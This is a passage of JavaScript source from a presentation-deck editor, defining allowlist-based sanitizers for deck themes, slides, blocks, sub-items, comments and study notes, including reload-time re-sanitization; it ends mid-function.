const THEME_HEX = /^#([0-9a-f]{3}|[0-9a-f]{6})$/i;
// Type check first, never coerce (a non-string gives ""). Emits the canonical
// form, not the input bytes.
function themeHex(v) {
  if (typeof v !== "string") return "";
  const m = THEME_HEX.exec(v.trim());
  if (!m) return "";
  const h = m[1].toLowerCase();
  return "#" + (h.length === 3 ? h[0] + h[0] + h[1] + h[1] + h[2] + h[2] : h);
}
// One sanitizer for deck.theme and slide.theme, on every door (import, storage
// reload, slide edits through sanitizeSlide). Builds a new object from the
// allowlists above (own keys only); an invalid value is dropped, not kept.
// Gives null when nothing usable is left.
function sanitizeTheme(raw) {
  if (!isPlainDeckObject(raw)) return null;
  const own = (o, k) => Object.prototype.hasOwnProperty.call(o, k);
  const out = {};
  if (own(raw, "id") && typeof raw.id === "string" && THEME_PRESET_IDS.has(raw.id)) out.id = raw.id;
  if (own(raw, "tokens") && isPlainDeckObject(raw.tokens)) {
    const t = {};
    for (const k of THEME_TOKEN_KEYS) if (own(raw.tokens, k)) { const c = themeHex(raw.tokens[k]); if (c) t[k] = c; }
    if (Object.keys(t).length) out.tokens = t;
  }
  if (own(raw, "fonts") && isPlainDeckObject(raw.fonts)) {
    const f = {};
    for (const k of THEME_FONT_ROLES) if (own(raw.fonts, k) && typeof raw.fonts[k] === "string" && THEME_FONT_STACKS.has(raw.fonts[k])) f[k] = raw.fonts[k];
    if (Object.keys(f).length) out.fonts = f;
  }
  return out.tokens || out.fonts ? out : null;
}
// Storage-reload backstop. The key is ALWAYS set (value or null): LOAD spreads
// the payload over state, so a stored deck without a theme must not keep the
// theme of the deck that was open before.
function resanitizeLoadedTheme(data) {
  if (data && typeof data === "object") data.theme = sanitizeTheme(data.theme);
  return data;
}

// ━━━ Deck-ingress key allowlists ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
// SECURITY (deck ingress): sanitizeSlide/sanitizeBlock used to start from a
// wholesale copy of the caller's object, so ANY key an untrusted deck (file,
// clipboard, startup patch, Vera tool result) chose rode into app state, was
// persisted, and was handed to every renderer/exporter downstream. Ingress is
// now an ALLOWLIST — same shape as SAFE_STYLE_KEYS for style objects: only the
// keys below are copied, everything else is dropped. This keeps the attack
// surface equal to the set of fields the app actually reads.
//
// The `_` prefix is a RESERVED renderer-private namespace. Internal flags
// (_gridCell, _solo, _virtual, and any future one) are set by our own code
// AFTER sanitization; a deck must never be able to forge one and pin itself
// into a layout branch the author never selected. Neither set therefore holds
// a `_` key, and building from the allowlist drops them by construction.
//
// MAINTENANCE: these two sets are the single source of truth for the key-drift
// check in tools/vela-dev/scripts/lint.py, which fails the build when
// part-blocks.jsx / part-slides.jsx read a slide.<key> or block.<key> that is
// not listed (or `_`-prefixed). Adding a renderer feature means adding its key
// here in the same change.
const SAFE_SLIDE_KEYS = new Set([
  // content
  "blocks", "L", "R", "layout",
  // legacy top-level content fields (pre-block decks; still sanitized above)
  "title", "subtitle", "quote", "author", "bullets",
  // theme / background
  "bg", "bgGradient", "bgImage", "color", "mutedColor", "accent", "theme",
  // layout & spacing
  "align", "verticalAlign", "padding", "gap",
  "splitGap", "contentFlex", "imageFlex", "imageCols",
  // presentation metadata
  "duration", "timeLock", "hidden", "reviewed", "story", "notes", "speakerNotes", "studyNotes",
  "comments", "image",
]);
const SAFE_BLOCK_KEYS = new Set([
  // identity / shared. NOTE: `blocks` is deliberately absent — only a GRID CELL
  // carries a blocks array (handled by the grid branch below), never a block
  // itself, so `blocks` is a slide-only key (see SLIDE_ONLY_KEYS in part-engine).
  "type", "hidden", "style", "link", "items", "quadrants",
  "text", "content", "title", "label", "value", "name", "caption", "author",
  // typography
  "size", "align", "weight", "bold", "italic",
  "titleSize", "textSize", "labelSize", "sublabelSize", "captionSize",
  // color
  "color", "bg", "border", "borderColor", "titleColor", "textColor",
  "labelColor", "sublabelColor", "captionColor", "dateColor", "dotColor",
  "lineColor", "numberColor", "trackColor", "cellColor", "headerBg",
  "headerColor", "arrowColor", "gateColor", "loopColor", "annotationColor",
  "iconColor", "iconBg",
  // box / spacing
  "gap", "padding", "spacing", "maxWidth", "maxHeight", "height", "h",
  "rounded", "shadow", "bordered", "compact", "striped", "hideDivider",
  // media
  "src", "alt", "fit", "markup",
  // code
  "lang", "copy",
  // icon
  "icon", "iconShape", "circle", "strokeWidth",
  // table
  "headers", "rows", "cols",
  // flow / steps / timeline / cycle
  "direction", "connectorStyle", "activeStep",
  "gateIcon", "gateLabel", "loop", "loopLabel", "loopStyle",
  "centerLabel", "centerSub",
  // progress
  "showValue", "showIcons", "showLabels", "annotation",
  "leftLabel", "rightLabel", "leftIcon", "rightIcon",
  // comparison / matrix
  "dividerLabel", "variant", "xLeft", "xRight", "yTop", "yBottom",
  // callout
  "reveal",
]);

// Numeric slide fields: key → [min, max, integer?]. Deck input is coerced to a
// finite number and clamped; anything else (NaN, Infinity, "3; x", objects) is
// dropped so it can never reach a layout/CSS sink as an arbitrary token. The
// bounds are layout-sanity limits taken from how the renderer consumes each on
// the 960×540 canvas:
//   imageCols             — CSS grid track count for a run of adjacent images
//                           (1..6 cells across; beyond that a cell is unreadable)
//   gap / splitGap        — px gap between blocks / between columns (0..200 of 540)
//   contentFlex/imageFlex — flex-grow ratio of the two columns (0.1..20)
const SLIDE_NUMERIC_BOUNDS = {
  imageCols: [1, 6, true],
  gap: [0, 200, false],
  splitGap: [0, 200, false],
  contentFlex: [0.1, 20, false],
  imageFlex: [0.1, 20, false],
};
// Slide keyword scalars (layout, align, verticalAlign): a short lower-case token.
const SLIDE_KEYWORD_OK = /^[a-z][a-z0-9-]{0,31}$/;
function clampDeckNumber(v, min, max, isInt) {
  const n = typeof v === "number" ? v
    : (typeof v === "string" && v.trim() !== "" ? Number(v) : NaN);
  if (!Number.isFinite(n)) return undefined;
  const c = Math.min(max, Math.max(min, n));
  return isInt ? Math.round(c) : c;
}

// Nesting cap for grid → items[].blocks[] recursion. A deck is a data file, so a
// deeply self-nested structure is never authored content — it is a cheap way to
// blow the stack (or the render tree) at load. Blocks deeper than this are dropped.
const MAX_BLOCK_DEPTH = 4;
// Block keys that hold an array. `headers` / `rows` are table-only: no other
// renderer reads them, so on other types they are deleted (they would keep raw
// nested content that no branch cleans).
const BLOCK_ARRAY_KEYS = new Set(["items", "quadrants", "headers", "rows"]);
// Block text keys -> length limit. String or finite number in, sanitized text out.
// A limit is never lower than the limit before v13.96: the editor writes these
// values and the next reload sanitizes them again, so a lower limit would cut
// user text. The first two rows had these limits before; the last two rows had
// none and get a generous one.
const BLOCK_TEXT_LIMITS = new Map([
  ["text", 2000], ["content", 2000], ["label", 200], ["caption", 500], ["author", 200], ["value", 100], ["title", 500],
  ["loopLabel", 200], ["alt", 500], ["centerLabel", 200], ["centerSub", 200], ["annotation", 500],
  ["gateLabel", 2000], ["dividerLabel", 2000], ["leftLabel", 2000], ["rightLabel", 2000],
  ["xLeft", 2000], ["xRight", 2000], ["yTop", 2000], ["yBottom", 2000],
]);
// Block keys that the renderers read with string methods, compare with fixed
// keywords, or use as a key of a size table: a short string token. No enum copy
// here (it could drift from the renderers): type + length + reserved-name rule.
// The SIZE keys can also be a number.
const BLOCK_TOKEN_MAX = 64;
const BLOCK_STRING_TOKEN_KEYS = new Set(["lang", "name", "icon", "gateIcon", "leftIcon", "rightIcon", "iconShape", "align", "fit", "direction", "connectorStyle", "loopStyle", "variant"]);
const BLOCK_SIZE_TOKEN_KEYS = new Set(["size", "weight", "titleSize", "textSize", "labelSize", "sublabelSize", "captionSize"]);
// Block keys that are a string or nothing; each has its own gate in sanitizeBlock.
const BLOCK_STRING_KEYS = new Set(["link", "src", "markup"]);

// ━━━ Block sub-items (elements of `items` / `quadrants`, and their nested `items`) ━━━
// ONE sanitizer for all block types. Before v13.96 each type had its own branch
// and each branch cleaned some fields only; a type with no branch kept its
// sub-items raw. Rules for one element object (sanitizeSubItem):
//   - reserved own keys (isReservedObjectKey) are dropped;
//   - `items`  : array only, recursive, at most MAX_BLOCK_DEPTH levels;
//   - `style`  : sanitizeStyle;   `link` / `href` : sanitizeUrl (string only);
//   - `icon`   : short string;    `blocks` : grid cells only (set by the caller);
//   - text keys (SUBITEM_TEXT_KEYS and the keys of the rule `limits`): string
//                or finite number -> sanitizeString with the limit; a boolean
//                is dropped;
//   - other    : string (sanitizeString, capped), finite number, boolean, null.
//                Objects and arrays are deleted.
// Rules for the array (sanitizeSubItems), from the per-type `rule`:
//   max      - count cap. Real decks use 2-12 elements (bullets up to about 20);
//              the caps are the limits that the type branches had before, and
//              SUBITEM_MAX_COUNT for a list that had no cap before.
//   str      - a string element is kept as sanitized text with this limit
//   fill     - a wrong-type element is replaced by this safe empty element
//              (position matters: grid cells, quadrants, points); without
//              `fill` it is dropped
//   needText - an object element must have a non-empty string `text`
//   only     - keep these keys only
//   limits   - text limits of the type (the limits that its branch had
//              before); a string with no limit here gets SUBITEM_MAX_STRING
//   value    - "text": value -> text; "percent": number -> 0..100
//   points   - rule for the nested `items` (default: SUBITEM_DEFAULT_RULE)
// No cap or limit is lower than before v13.96 (a reload must not cut content
// that the editor wrote): a key or list with no limit before gets a generous one.
// The `_` / `--` key drops and the color / paint / layout scrub stay in
// scrubSubObject, which sanitizeBlock runs on the result.
const SUBITEM_MAX_COUNT = 200;
const SUBITEM_MAX_STRING = 2000;
const SUBITEM_ICON_MAX = 64;
const SUBITEM_TEXT_KEYS = new Set(["text", "label", "title", "sublabel", "date"]);
const SUBITEM_LIST_LIMITS = { text: 1000, label: 200, title: 500, sublabel: 200, date: 50 };
const SUBITEM_POINT_RULE = { max: 10, str: 500, fill: () => "", needText: true, limits: { text: 500 } };
const SUBITEM_SIDE_RULE = { max: 4, limits: { title: 200 }, points: SUBITEM_POINT_RULE };
const SUBITEM_LIST_RULE = { max: 20, limits: SUBITEM_LIST_LIMITS };
const SUBITEM_DEFAULT_RULE = { max: SUBITEM_MAX_COUNT, str: SUBITEM_MAX_STRING };
// `quadrants` had no rule before v13.96: generous cap, position kept.
const SUBITEM_QUADRANT_RULE = { max: SUBITEM_MAX_COUNT, fill: () => ({}) };
const SUBITEM_RULES = new Map([
  ["bullets", { max: 50, str: 1000, fill: () => "", needText: true, only: ["text", "icon", "link"], limits: { text: 1000 } }],
  ["grid", { max: 6, fill: () => ({}), blocks: true }],
  ["icon-row", { max: 20, str: 500, limits: { text: 500, label: 200, title: 500 }, value: "text" }],
  ["checklist", { max: 20, str: 1000, limits: SUBITEM_LIST_LIMITS }],
  ["progress", { max: 20, limits: { label: 200, value: 20 }, value: "percent" }],
  ["comparison", SUBITEM_SIDE_RULE], ["matrix", SUBITEM_SIDE_RULE],
  ...["flow", "steps", "timeline", "tag-group", "funnel", "cycle", "number-row"].map((t) => [t, SUBITEM_LIST_RULE]),
]);
function sanitizeSubItem(it, rule, depth) {
  const c = {};
  for (const k of Object.keys(it)) {
    if (isReservedObjectKey(k)) continue;
    const v = it[k];
    const t = typeof v;
    if (k === "items") {
      if (Array.isArray(v) && depth < MAX_BLOCK_DEPTH) c.items = sanitizeSubItems(v, rule.points || SUBITEM_DEFAULT_RULE, depth + 1);
    } else if (k === "blocks") {
      if (rule.blocks) c.blocks = null; // placeholder (keeps the key position); the grid branch fills it
    } else if (k === "style") {
      const s = sanitizeStyle(v);
      if (s && Object.keys(s).length) c.style = s;
    } else if (k === "link" || k === "href") {
      if (t === "string") c[k] = sanitizeUrl(v);
    } else if (k === "icon") {
      if (t === "string" && v.length <= SUBITEM_ICON_MAX) c.icon = sanitizeString(v, SUBITEM_ICON_MAX);
    } else if (k === "value" && rule.value === "text") {
      // The number 0 stays a number (as before v13.96: the renderers read it as "not set").
      if (t === "string" || (t === "number" && Number.isFinite(v))) c.value = v === 0 ? 0 : sanitizeString(deckText(v), 100);
    } else if (t === "string") {
      c[k] = sanitizeString(v, (rule.limits && rule.limits[k]) || SUBITEM_MAX_STRING);
    } else if (t === "number") {
      if (!Number.isFinite(v)) continue;
      if (SUBITEM_TEXT_KEYS.has(k)) c[k] = String(v);
      else c[k] = k === "value" && rule.value === "percent" ? Math.max(0, Math.min(v, 100)) : v;
    } else if (t === "boolean") {
      // A boolean is a flag (checked, done, highlight, ...), never a text.
      if (!SUBITEM_TEXT_KEYS.has(k) && !(rule.limits && k in rule.limits)) c[k] = v;
    } else if (v === null) {
      c[k] = v;
    }
  }
  return c;
}
function sanitizeSubItems(arr, rule, depth = 0) {
  const out = [];
  for (const it of arr.slice(0, rule.max)) {
    if (typeof it === "string" && rule.str) { out.push(sanitizeString(it, rule.str)); continue; }
    if (!isPlainDeckObject(it) || (rule.needText && !(typeof it.text === "string" && it.text))) {
      if (rule.fill) out.push(rule.fill());
      continue;
    }
    const c = sanitizeSubItem(it, rule, depth);
    if (!rule.only) { out.push(c); continue; }
    const picked = {};
    for (const k of rule.only) if (c[k]) picked[k] = c[k];
    if (!("text" in picked)) picked.text = "";
    out.push(picked);
  }
  return out;
}

function sanitizeBlock(block, depth = 0) {
  if (!block || typeof block !== "object" || Array.isArray(block)) return null;
  if (!SAFE_BLOCK_TYPES.has(block.type)) return null;
  if (depth > MAX_BLOCK_DEPTH) return null;
  // Allowlist copy (see SAFE_BLOCK_KEYS): unknown and `_`-prefixed keys never
  // enter `clean`, so the rest of this function only ever sees known fields.
  const clean = {};
  for (const k of SAFE_BLOCK_KEYS) {
    if (Object.prototype.hasOwnProperty.call(block, k)) clean[k] = block[k];
  }
  // `hidden` (element visibility toggle) — coerce to a strict boolean so a
  // non-boolean value can never reach layout/render logic.
  if ("hidden" in clean) { if (clean.hidden === true) clean.hidden = true; else delete clean.hidden; }
  // Type clamp (v13.96). Each block key is held to its real JSON type. The rule
  // does not depend on truthiness: 0, false and "" get the rule of their type.
  // Fail closed: the wrong type is deleted and the renderer uses its default.
  // `null` stays (an unset field; the renderers read it as missing).
  //   items / quadrants / headers / rows - array (headers / rows: table only)
  //   style                              - plain object
  //   text keys (BLOCK_TEXT_LIMITS)      - string or finite number -> sanitized text
  //   token keys                         - short string (SIZE keys: or a number)
  //   link / src / markup                - string; each has its own gate below
  //   all other keys                     - string, finite number or boolean
  for (const k of Object.keys(clean)) {
    const v = clean[k];
    if (k === "type" || v === null) continue;
    const t = typeof v;
    const isText = BLOCK_TEXT_LIMITS.has(k);
    const stringOnly = BLOCK_STRING_KEYS.has(k) || BLOCK_STRING_TOKEN_KEYS.has(k);
    let keep;
    if (BLOCK_ARRAY_KEYS.has(k)) keep = Array.isArray(v) && (clean.type === "table" || (k !== "headers" && k !== "rows"));
    else if (k === "style") keep = isPlainDeckObject(v);
    else if (t === "string") keep = true;
    else if (t === "number") keep = Number.isFinite(v) && !stringOnly;
    else keep = t === "boolean" && !isText && !stringOnly && !BLOCK_SIZE_TOKEN_KEYS.has(k);
    if (!keep) { delete clean[k]; continue; }
    // `value: 0` stays the number 0 (as before v13.96: the renderers read it as "not set").
    if (isText) clean[k] = k === "value" && v === 0 ? 0 : sanitizeString(deckText(v), BLOCK_TEXT_LIMITS.get(k));
    else if (t === "string" && (BLOCK_STRING_TOKEN_KEYS.has(k) || BLOCK_SIZE_TOKEN_KEYS.has(k))) {
      if (v.length > BLOCK_TOKEN_MAX || isReservedObjectKey(v)) delete clean[k];
      else clean[k] = sanitizeString(v, BLOCK_TOKEN_MAX);
    }
  }
  // The text keys above also reach the Markdown exporter: HTML is stripped at
  // ingress so no field relies on the export encoder alone (complete mediation).
  if ("link" in clean && clean.link !== null) clean.link = sanitizeUrl(clean.link);
  // Image block <img src> auto-fetches on render. Vela decks load nothing
  // external, so restrict to inline data:image/* (no network, no data:text/html).
  // Mirrors the branding-logo rule (data:-only). (v12.59)
  if (clean.src && clean.type === "image") {
    clean.src = sanitizeImageDataUri(sanitizeUrl(clean.src, ["data:"]));
  }
  // Sub-items: one shared sanitizer for each type (see sanitizeSubItems).
  if (Array.isArray(clean.items)) {
    const rawItems = clean.items;
    clean.items = sanitizeSubItems(rawItems, SUBITEM_RULES.get(clean.type) || SUBITEM_DEFAULT_RULE);
    if (clean.type === "grid") {
      // The grid rule keeps one output cell for each input cell (wrong-type
      // cell -> empty cell), so index i is the same cell in both arrays.
      // NOTE: pass the recursion depth explicitly — a bare `.map(sanitizeBlock)`
      // would hand the array INDEX to the depth parameter.
      // Cap nested breadth too: without this, a grid cell can carry an
      // unbounded blocks array (and each may itself be a grid), bypassing the
      // 30-blocks/slide breadth limit the slide-level arrays enforce.
      clean.items.forEach((cell, i) => {
        const raw = isPlainDeckObject(rawItems[i]) ? rawItems[i].blocks : null;
        cell.blocks = Array.isArray(raw) ? raw.slice(0, 30).map((b) => sanitizeBlock(b, depth + 1)).filter(Boolean) : [];
      });
    }
  }
  if (Array.isArray(clean.quadrants)) clean.quadrants = sanitizeSubItems(clean.quadrants, SUBITEM_QUADRANT_RULE);
  if (clean.type === "table") {
    // A headers / rows value that is not an array is deleted by the type clamp
    // above (the renderer takes its column count from these). Each cell goes
    // through deckText, so a cell is text and nesting ends at the cell level.
    if (Array.isArray(clean.headers)) clean.headers = clean.headers.slice(0, 10).map((h) => sanitizeString(deckText(h), 200));
    if (Array.isArray(clean.rows)) clean.rows = clean.rows.slice(0, 30).map((row) =>
      Array.isArray(row) ? row.slice(0, 10).map((cell) => sanitizeString(deckText(cell), 500)) : []
    );
  }
  if (clean.type === "svg") {
    // DOM-based sanitization (same pipeline as study-notes/chat diagrams). The previous
    // regex chain was bypassable: unquoted and whitespace-obfuscated javascript:/data: URIs
    // in href/xlink:href survived it, yielding stored XSS on click.
    clean.markup = typeof clean.markup === "string" ? sanitizeSvgMarkup(clean.markup.slice(0, 50000)) : "";
  }
  // Guard: style must be allowlisted CSS keys with non-url values — see
  // sanitizeStyle (audit 2025-05, H2 CSS-exfil fix).
  if ("style" in clean) {
    const s = sanitizeStyle(clean.style);
    if (s && Object.keys(s).length) clean.style = s;
    else delete clean.style;
  }
  // Strip CSS auto-load values from color/background scalars on the block
  // itself (the allowlisted top-level object). See scrubColorFields above. (v12.61)
  scrubColorFields(clean);
  scrubLayoutFields(clean);
  // Harden deck SUB-OBJECTS recursively (list items, grid cells, matrix
  // quadrants, comparison sides + their nested points): scrub color/layout/style
  // values on every nested object and drop the `_`-prefixed private namespace.
  // Unlike the top-level object these are raw-spread and keep arbitrary keys, so
  // the scrubbers are their only backstop — apply them at every level, not just
  // the first. See scrubSubObject above. (v13.24)
  if (Array.isArray(clean.items)) scrubSubObject(clean.items);
  if (Array.isArray(clean.quadrants)) scrubSubObject(clean.quadrants);
  return clean;
}

const VALID_COMMENT_STATUSES = new Set(["open", "resolved"]);
const MAX_COMMENTS = 500;

function sanitizeComment(c) {
  if (!c || typeof c !== "object") return null;
  return {
    id: typeof c.id === "string" && !isReservedObjectKey(c.id.slice(0, 40)) ? c.id.slice(0, 40) : "c_" + uid(),
    text: sanitizeString(c.text || "", 1000),
    anchor: typeof c.anchor === "string" ? sanitizeString(c.anchor, 200) : null,
    // An array index of a block in the slide: a small non-negative integer.
    blockIndex: Number.isInteger(c.blockIndex) && c.blockIndex >= 0 && c.blockIndex < 1000 ? c.blockIndex : null,
    status: VALID_COMMENT_STATUSES.has(c.status) ? c.status : "open",
    // null, not now(): a stamp here changed an unchanged deck on each open (CR01).
    createdAt: typeof c.createdAt === "string" ? c.createdAt.slice(0, 30) : null,
    resolvedAt: typeof c.resolvedAt === "string" ? c.resolvedAt.slice(0, 30) : null,
  };
}

// ━━━ Offline Study Notes sanitizer ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
// Slide-level `studyNotes` field: pre-authored student-mode content that renders
// with zero API calls. Shape: { text, diagram?, questions?, glossary? }.
// Rich text (parseInline), inline X-Ray links ([label](url) + [term](#key)),
// optional inline SVG diagram, up to 6 follow-up questions, and a glossary map.
function sanitizeStudyNotes(raw) {
  if (!raw || typeof raw !== "object" || Array.isArray(raw)) return undefined;
  const out = {};
  if (typeof raw.text === "string") {
    const t = sanitizeString(raw.text, 4000);
    if (t) out.text = t;
  }
  if (!out.text) return undefined; // text is required; drop the whole block otherwise
  if (typeof raw.diagram === "string" && raw.diagram.trim()) {
    const svg = sanitizeSvgMarkup(raw.diagram.slice(0, 8000));
    if (svg) out.diagram = svg;
  }
  if (Array.isArray(raw.questions)) {
    const qs = raw.questions.slice(0, 6)
      .map((q) => sanitizeString(deckText(q), 160))
      .filter((q) => q.length > 0);
    if (qs.length) out.questions = qs;
  }
  if (raw.glossary && typeof raw.glossary === "object" && !Array.isArray(raw.glossary)) {
    const gl = {};
    let count = 0;
    for (const [k, v] of Object.entries(raw.glossary)) {
      if (count >= 24) break;
      if (typeof k !== "string" || !v || typeof v !== "object") continue;
      const key = k.toLowerCase().replace(/[^\w\-]/g, "").slice(0, 48);
      // The key becomes a key of the plain `gl` object: no reserved names.
      if (!key || isReservedObjectKey(key)) continue;
      const def = sanitizeString(typeof v.definition === "string" ? v.definition : "", 400);
      if (!def) continue;
      const entry = { definition: def };
      if (typeof v.url === "string" && v.url.trim()) {
        const safe = sanitizeUrl(v.url.trim());
        if (safe) entry.url = safe;
      }
      gl[key] = entry;
      count++;
    }
    if (Object.keys(gl).length) out.glossary = gl;
  }
  return out;
}

function sanitizeSlide(slide) {
  if (!slide || typeof slide !== "object") return null;
  // Allowlist copy (see SAFE_SLIDE_KEYS): unknown and `_`-prefixed keys are
  // dropped here, so no deck-supplied field can impersonate a renderer-private
  // flag or ride along into storage/export.
  const clean = {};
  for (const k of SAFE_SLIDE_KEYS) {
    if (Object.prototype.hasOwnProperty.call(slide, k)) clean[k] = slide[k];
  }
  // Type + range at ingress for the numeric layout fields (see SLIDE_NUMERIC_BOUNDS).
  for (const k in SLIDE_NUMERIC_BOUNDS) {
    if (!(k in clean)) continue;
    const [min, max, isInt] = SLIDE_NUMERIC_BOUNDS[k];
    const n = clampDeckNumber(clean[k], min, max, isInt);
    if (n === undefined) delete clean[k]; else clean[k] = n;
  }
  // Type clamps (v13.96) for the other slide scalars. Each one is read by the
  // renderers with string / number methods or in arithmetic, so the wrong JSON
  // type is deleted here (fail closed) and the reader uses its default.
  //   duration                  - seconds; finite number, 0..24 h
  //   timeLock                  - boolean
  //   layout/align/verticalAlign - short keyword token; the renderers compare
  //                               it with their own fixed values (no second
  //                               enum copy here that could drift)
  //   image                     - legacy inline image: data:image/* only, the
  //                               same rule as bgImage below
  //   blocks/L/R/bullets/comments - arrays only
  if ("duration" in clean) {
    const d = clampDeckNumber(clean.duration, 0, 86400, false);
    if (d === undefined) delete clean.duration; else clean.duration = d;
  }
  if ("timeLock" in clean && typeof clean.timeLock !== "boolean") delete clean.timeLock;
  for (const k of ["layout", "align", "verticalAlign"]) {
    if (k in clean && !(typeof clean[k] === "string" && SLIDE_KEYWORD_OK.test(clean[k]) && !isReservedObjectKey(clean[k]))) delete clean[k];
  }
  if ("image" in clean) {
    const im = typeof clean.image === "string" ? sanitizeImageDataUri(sanitizeUrl(clean.image, ["data:"])) : "";
    if (im) clean.image = im; else delete clean.image;
  }
  for (const k of ["blocks", "L", "R", "bullets", "comments"]) {
    if (k in clean && !Array.isArray(clean[k])) delete clean[k];
  }
  // `hidden` (slide excluded from presentation/counts) — strict boolean only.
  if ("hidden" in clean) { if (clean.hidden === true) clean.hidden = true; else delete clean.hidden; }
  // `reviewed` (editor review-cycle mark; never rendered or exported) — strict boolean only.
  if ("reviewed" in clean) { if (clean.reviewed === true) clean.reviewed = true; else delete clean.reviewed; }
  // `story` (Present shows the slide's images one by one) — strict boolean only.
  // Any other shape is deleted, never coerced: it gates a presentation mode, so
  // a truthy string/number from a deck must not switch it on.
  if ("story" in clean) { if (clean.story === true) clean.story = true; else delete clean.story; }
  // `theme` (per-slide theme override): the shared theme sanitizer; nothing
  // usable left -> the key is deleted. No `id` on a slide: a slide overrides
  // tokens and fonts, it cannot switch the deck's preset.
  if ("theme" in clean) { const th = sanitizeTheme(clean.theme); if (th) delete th.id; if (th) clean.theme = th; else delete clean.theme; }
  // NOTE: wrap the sanitizeBlock calls — a bare `.map(sanitizeBlock)` would pass
  // the array INDEX into the recursion-depth parameter.
  if (Array.isArray(clean.blocks)) clean.blocks = clean.blocks.slice(0, 30).map((b) => sanitizeBlock(b)).filter(Boolean);
  if (Array.isArray(clean.L)) clean.L = clean.L.slice(0, 30).map((b) => sanitizeBlock(b)).filter(Boolean);
  if (Array.isArray(clean.R)) clean.R = clean.R.slice(0, 30).map((b) => sanitizeBlock(b)).filter(Boolean);
  // Text scalars: the rule does not depend on truthiness. A string is
  // sanitized; a value of another type is deleted; `null` stays (unset).
  for (const [k, n] of [["title", 500], ["subtitle", 500], ["quote", 2000], ["author", 200]]) {
    if (!(k in clean) || clean[k] === null) continue;
    if (typeof clean[k] === "string") clean[k] = sanitizeString(clean[k], n); else delete clean[k];
  }
  // Speaker/presenter notes are plain-text metadata that the Markdown exporter
  // emits — HTML-strip them at ingress so no field depends on the export encoder
  // alone (defense-in-depth, complete mediation).
  // A string or a finite number is note text; a boolean / object / array is
  // deleted (not changed into text such as "false").
  for (const k of ["speakerNotes", "notes"]) {
    const v = clean[k];
    if (v == null) continue;
    if (typeof v === "string" || (typeof v === "number" && Number.isFinite(v))) clean[k] = sanitizeString(deckText(v), 5000);
    else delete clean[k];
  }
  if (Array.isArray(clean.bullets)) clean.bullets = clean.bullets.slice(0, 30).map((b) => sanitizeString(deckText(b), 1000));
  if (Array.isArray(clean.comments)) clean.comments = clean.comments.slice(0, MAX_COMMENTS).map(sanitizeComment).filter(Boolean);
  if (clean.studyNotes) {
    const sn = sanitizeStudyNotes(clean.studyNotes);
    if (sn) clean.studyNotes = sn; else delete clean.studyNotes;
  }
  // Slide background/color scalars (bg, bgGradient, color, accent, mutedColor)
  // feed inline CSS directly — scrub CSS auto-load values. See scrubColorFields. (v12.61)
  // sanitizeBlock also runs scrubLayoutFields on the analogous block-level layout
  // scalars (padding, gap, …) — apply the same pair here so the two ingress paths
  // stay consistent instead of one silently omitting a scrubber. (v13.26)
  scrubColorFields(clean);
  scrubLayoutFields(clean);
  // bgImage is a background *image* (auto-fetches on render). Restrict to inline
  // data:image/* — no network — matching the image block / branding-logo rule.
  if ("bgImage" in clean) {
    const s = typeof clean.bgImage === "string" ? sanitizeImageDataUri(sanitizeUrl(clean.bgImage, ["data:"])) : "";
    if (s) clean.bgImage = s; else delete clean.bgImage;
  }
  return clean;
}

// Deterministic short id from a string (djb2, base36). Used where a value is
// DERIVED from deck content during sanitize, so the same deck gives the same
// value on every open (CR01): a random id here made an unchanged deck look
// edited. Not a security primitive — the output is a fixed charset.
function stableIdFrom(str) {
  let h = 5381;
  for (let i = 0; i < str.length; i++) h = ((h << 5) + h + str.charCodeAt(i)) | 0;
  return (h >>> 0).toString(36);
}

function sanitizeItem(item) {
  if (!item || typeof item !== "object") return null;
  const comments = Array.isArray(item.comments) ? item.comments.slice(0, MAX_COMMENTS).map(sanitizeComment).filter(Boolean) : [];
  const createdAt = typeof item.createdAt === "string" ? item.createdAt.slice(0, 30) : null;
  // Migrate legacy notes to a module-level comment if no comments exist.
  // id + createdAt are derived from the module (not uid()/now()), so re-opening
  // the same deck gives the same comment (CR01).
  if (comments.length === 0 && typeof item.notes === "string" && item.notes.trim()) {
    const text = sanitizeString(item.notes.trim(), 1000);
    const seed = (typeof item.id === "string" ? item.id.slice(0, 64) : "") + "\u0000" + (typeof item.title === "string" ? item.title.slice(0, 200) : "") + "\u0000" + text;
    comments.push({ id: "c_n" + stableIdFrom(seed), text, anchor: null, blockIndex: null, status: "open", createdAt, resolvedAt: null });
  }
  return {
    id: uid(),
    title: sanitizeString(item.title || "Untitled", 200),
    notes: typeof item.notes === "string" ? sanitizeString(item.notes, 2000) : "",
    comments,
    status: VALID_STATUSES.has(item.status) ? item.status : "todo",
    importance: VALID_IMPORTANCES.has(item.importance) ? item.importance : "should",
    order: clampBrandingNumber(item.order, -1e6, 1e6, 0), // finite, sane range (same clamp helper as the branding numbers)
    slides: Array.isArray(item.slides) ? item.slides.slice(0, 100).map(sanitizeSlide).filter(Boolean) : [],
    // A missing createdAt stays absent (nothing reads it): stamping now() here
    // changed the deck on every open (CR01).
    ...(createdAt !== null ? { createdAt } : {}),
    ...(item.presentCard ? { presentCard: true } : {}),
  };
}

// SECURITY (storage-load re-sanitization): the boot path reads the deck back
// from persisted storage (localStorage / artifact storage) as raw
// `JSON.parse(...)` and used to dispatch it straight into LOAD, which only
// spreads the payload — it never re-runs sanitizeSlide. A slide that once
// reached state unsanitized (e.g. a value written before a sanitizer fix
// shipped, or via any future ingestion gap) would therefore reload — and keep
// reloading — with its dangerous value intact: the value is JSON-native, so it
// round-trips through storage perfectly. This is the persistence leg of the
// same "trust the ingress sanitizer, nothing else" gap; every OTHER load path
// (file import, startup-patch merge) already runs validateAndSanitizeDeck.
//
// Unlike validateAndSanitizeDeck (built for a fresh deck IMPORT — it discards
// ids, chat history, selection, branding, etc. and is not safe to use for a
// normal boot reload), this helper re-sanitizes ONLY the slide content inside
// an already-loaded lanes tree: ids, comments, order, and every other item/lane
// field are left exactly as read. It exists purely to re-run the same
// sanitizeSlide() gate (allowlist copy + scrubCssFields fail-closed delete) that
// every fresh-ingress path already gets, so a persisted deck can never be more
// trusted than a freshly-supplied one. (v13.26)
function resanitizeLoadedLanes(lanes) {
  if (!Array.isArray(lanes)) return lanes;
  return lanes.map((lane) => {
    if (!lane || typeof lane !== "object") return lane;
    // Reserved own keys (isReservedObjectKey) are dropped from each lane and
    // item: a later copy of the object must not get a deck-chosen prototype.
    const items = Array.isArray(lane.items) ? lane.items.map((item) => {
      if (!item || typeof item !== "object") return item;
      const it = withoutReservedKeys(item);
